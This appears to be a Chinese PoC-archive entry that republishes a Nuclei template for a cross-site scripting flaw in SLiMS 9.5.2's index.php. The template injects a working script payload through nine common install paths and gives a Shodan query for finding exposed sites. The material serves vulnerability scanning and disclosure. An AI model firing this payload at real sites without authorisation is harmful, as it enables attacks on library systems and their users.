---
title: 'slims-9-xss-index: Senayan Library Management System v9.5.2 (Bulian) - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: slims
product: Senayan Library Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/slims-9-xss-index.yaml
biupoc_url: https://poc.biu.life/ti/d0awVZD2SbgS6aP_8k9xv7BptxjtjnP9RFh6isyxpeJK1Gh7AraKWiSZ4kJizJyM3fE4id00SvoMnuxAKHkO_I0T9psZSnFQ3qfqwPSNqxe44zqOwTtCPWRKAf-lJ2_Fzir66dkcM2biGhTYQ2w
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13055201409
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.3
- https://github.com/slims/slims9_bulian/issues/185
- https://www.exploit-db.com/exploits/51211
- https://vulners.com/zdt/1337DAY-ID-38158
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/slims-9-xss-index.yaml
- https://app.opencve.io/cve/?vendor=slims
- https://scanrepeat.com/vulnerability-database/senayan-library-management-system-cross-site-scripting
---

# slims-9-xss-index: Senayan Library Management System v9.5.2 (Bulian) - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d0awVZD2SbgS6aP_8k9xv7BptxjtjnP9RFh6isyxpeJK1Gh7AraKWiSZ4kJizJyM3fE4id00SvoMnuxAKHkO_I0T9psZSnFQ3qfqwPSNqxe44zqOwTtCPWRKAf-lJ2_Fzir66dkcM2biGhTYQ2w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Senayan Library Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SLiMS 9.5.2 (Bulian) vulnerable to Cross-Site Scripting in index.php. When injected, website will execute the payload repeatedly

## PoC

```yaml
id: slims-9-xss-index

info:
  name: Senayan Library Management System v9.5.2 (Bulian) - Cross-Site Scripting
  author: nblirwn
  severity: medium
  description: |
    SLiMS 9.5.2 (Bulian) vulnerable to Cross-Site Scripting in index.php. When injected, website will execute the payload repeatedly
  reference:
    - https://github.com/slims/slims9_bulian/issues/185
  metadata:
    verified: true
    max-request: 8
    vendor: slims
    product: senayan_library_management_system
    shodan-query: html:'content="SLIMS'
  tags: senayan,xss,slims,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/perpustakaan/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/slims/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/perpustakaan/slims/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/e-library/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/perpus/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/digilib/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/bulian/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"
      - "{{BaseURL}}/library/index.php/%22--%3E<script>alert(document.domain)</script>/index.php"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<script>alert(document.domain)</script>'
          - 'SLiMS'
          - 'name="author'
        condition: and

      - type: word
        part: content_type
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220373fd92bc65bc342d935d8fd89bdeaa412c6d1aced597d71c9bab08d835f3388022100ff104842d043a56b304a750198481a65b73852b4497252beb8d56744fa2c3f91:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_slims-9-xss-index-senayan-library-management-system-v9-5-2-bulian-cross-site-scripting.yaml`](../../pocs/2025/2025_slims-9-xss-index-senayan-library-management-system-v9-5-2-bulian-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/slims-9-xss-index.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/13055201409
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.3
- https://github.com/slims/slims9_bulian/issues/185
- https://www.exploit-db.com/exploits/51211
- https://vulners.com/zdt/1337DAY-ID-38158
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/slims-9-xss-index.yaml
- https://app.opencve.io/cve/?vendor=slims
- https://scanrepeat.com/vulnerability-database/senayan-library-management-system-cross-site-scripting
